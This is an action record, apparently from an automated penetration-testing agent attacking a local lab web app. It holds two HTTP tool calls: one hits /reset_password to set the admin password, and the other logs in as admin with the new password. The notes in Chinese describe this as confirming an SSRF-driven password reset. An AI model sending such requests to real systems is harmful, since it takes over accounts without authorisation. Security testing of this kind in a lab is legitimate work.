# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"direct_reset_password_get","params":{"method":"GET","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:32933/reset_password?username=admin\u0026newpassword=NewAdmin123!"},"reason":"直接请求 /reset_password，验证其是否真的做了 localhost 校验以及 admin 用户是否存在","tool_name":"do_http_request"},{"identifier":"login_as_admin_with_new_pw","params":{"form":{"password":"NewAdmin123!","username":"admin"},"method":"POST","redirect-times":0,"timeout":10,"url":"http://127.0.0.1:32933/login"},"reason":"用 SSRF 触发设置的密码尝试以 admin 登录，验证重置是否生效","tool_name":"do_http_request"}],"identifier":"direct_and_login_checks"}
```

